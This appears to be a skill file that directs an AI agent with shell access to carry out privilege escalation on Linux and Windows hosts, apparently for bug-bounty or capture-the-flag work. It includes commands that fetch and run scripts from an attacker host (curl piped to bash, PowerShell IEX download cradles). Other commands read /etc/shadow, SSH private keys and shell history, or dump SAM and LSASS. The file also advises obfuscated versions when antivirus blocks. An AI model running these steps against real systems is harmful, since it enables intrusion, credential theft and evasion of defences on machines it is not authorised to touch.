---
name: bb-privesc
description: |
  Privilege escalation enumeration and exploitation for Linux and Windows systems.
  Automatically detects OS and runs appropriate enumeration tools (linpeas/winpeas).
  Use this after obtaining initial shell access.
argument-hint: "[--os <linux|windows>] [--manual] [--upload-from <ip:port>]"
allowed-tools:
  - Bash
  - Read
  - Write
  - Glob
  - Grep
  - TodoWrite
---

# Privilege Escalation

## Overview
Comprehensive privilege escalation enumeration and exploitation guidance for both Linux and Windows systems.

## Phase 1: OS Detection & Basic Enumeration

### Detect OS
```bash
# Linux
uname -a
cat /etc/os-release

# Windows (PowerShell)
systeminfo
[System.Environment]::OSVersion
```

## Linux Privilege Escalation

### Automated Enumeration

#### LinPEAS
```bash
# Download and run
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | bash

# Or from attacker machine
curl http://<ATTACKER>:8000/linpeas.sh | bash

# Save output
./linpeas.sh -a | tee linpeas_output.txt
```

#### LinEnum
```bash
curl http://<ATTACKER>:8000/LinEnum.sh | bash
```

### Manual Enumeration

#### User & Permissions
```bash
# Current user info
id
whoami
groups

# Sudo permissions
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# SGID binaries
find / -perm -2000 -type f 2>/dev/null

# World-writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Capabilities
getcap -r / 2>/dev/null
```

#### System Information
```bash
# Kernel version
uname -a
cat /proc/version

# Distribution
cat /etc/issue
cat /etc/os-release

# Running processes
ps aux

# Installed packages
dpkg -l  # Debian
rpm -qa  # Red Hat

# Network connections
netstat -tulpn
ss -tulpn
```

#### Sensitive Files
```bash
# Readable shadow
cat /etc/shadow 2>/dev/null

# SSH keys
find / -name "id_rsa" -o -name "id_dsa" 2>/dev/null
cat /home/*/.ssh/id_rsa 2>/dev/null

# Password files
find / -name "*.password" -o -name "*password*" 2>/dev/null

# Config files
find / -name "*.conf" -type f 2>/dev/null | xargs grep -l "password" 2>/dev/null

# History files
cat /home/*/.bash_history 2>/dev/null
cat ~/.bash_history
```

#### Cron Jobs
```bash
# System cron
cat /etc/crontab
ls -la /etc/cron*

# User cron
crontab -l
cat /var/spool/cron/crontabs/*

# Watch for running cron
# Use pspy to monitor processes
```

### Common Linux Privesc Vectors

| Vector | Check | Exploit |
|--------|-------|---------|
| Sudo | `sudo -l` | GTFOBins for binaries |
| SUID | `find / -perm -4000` | GTFOBins |
| Cron | `/etc/crontab` | Writable scripts |
| Kernel | `uname -r` | searchsploit |
| Capabilities | `getcap -r /` | GTFOBins |
| Docker | `docker images` | Docker escape |
| LXC | `lxc list` | Container escape |
| NFS | `cat /etc/exports` | no_root_squash |
| Writeable /etc/passwd | `ls -la /etc/passwd` | Add root user |

### Kernel Exploits
```bash
# Check kernel version
uname -r

# Search for exploits
searchsploit linux kernel <version>

# Common ones:
# DirtyCow - Linux < 4.8.3
# DirtyPipe - Linux 5.8 - 5.16.11
```

## Windows Privilege Escalation

### Automated Enumeration

#### WinPEAS
```powershell
# Download and run
IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER>/winPEAS.ps1')

# Or run executable
.\winPEASany.exe

# Quiet mode
.\winPEASany.exe quiet
```

#### PowerUp
```powershell
IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER>/PowerUp.ps1')
Invoke-AllChecks
```

### Manual Enumeration

#### User & Permissions
```powershell
# Current user
whoami
whoami /priv
whoami /groups

# Local users
net users
net user <username>

# Local groups
net localgroup
net localgroup Administrators

# Domain users (if joined)
net user /domain
```

#### System Information
```powershell
# System info
systeminfo

# OS version
[System.Environment]::OSVersion.Version

# Hotfixes/patches
wmic qfe list

# Running processes
tasklist /v
Get-Process

# Services
wmic service list brief
Get-Service
```

#### Sensitive Files
```powershell
# SAM/SYSTEM (need admin)
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system

# Unattended install files
dir /s *unattend.xml *sysprep.inf *sysprep.xml 2>nul

# Web config files
dir /s web.config 2>nul

# PowerShell history
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

#### Services & Registry
```powershell
# Unquoted service paths
wmic service get name,pathname,startmode | findstr /i auto | findstr /i /v "C:\Windows"

# Modifiable services
accesschk.exe /accepteula -uwcqv "Authenticated Users" *

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Autoruns
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
```

### Common Windows Privesc Vectors

| Vector | Check | Exploit |
|--------|-------|---------|
| Unquoted Service | wmic | Hijack path |
| Weak Service Perms | accesschk | Modify binary |
| AlwaysInstallElevated | reg query | MSI payload |
| Token Impersonation | whoami /priv | Potato attacks |
| SAM Access | reg save | Hash dump |
| Stored Creds | cmdkey /list | runas /savecred |
| Kernel | systeminfo | Exploit suggester |

### Token Privileges
If you have these privileges, you can likely escalate:

| Privilege | Attack |
|-----------|--------|
| SeImpersonatePrivilege | PrintSpoofer, JuicyPotato |
| SeAssignPrimaryTokenPrivilege | Potato attacks |
| SeBackupPrivilege | Backup SAM/SYSTEM |
| SeRestorePrivilege | DLL hijacking |
| SeTakeOwnershipPrivilege | Take file ownership |
| SeDebugPrivilege | Dump LSASS |

## Output Format

```markdown
# Privilege Escalation: <TARGET>

## Current Access
- User:
- Groups:
- Privileges:

## System Information
| Property | Value |
|----------|-------|
| OS | |
| Kernel/Build | |
| Architecture | |

## Potential Vectors Found

### High Probability
1. [Vector with clear path]

### Medium Probability
1. [Vector requiring more work]

### Low Probability / Requires Research
1. [Possible but uncertain]

## Exploitation Attempts
| Vector | Result | Notes |
|--------|--------|-------|

## Root/Admin Flag
- Location:
- Content:
```

## Error Handling
- If curl not available, try wget or Python
- If can't write to disk, pipe directly to bash
- If antivirus blocks, try obfuscated versions
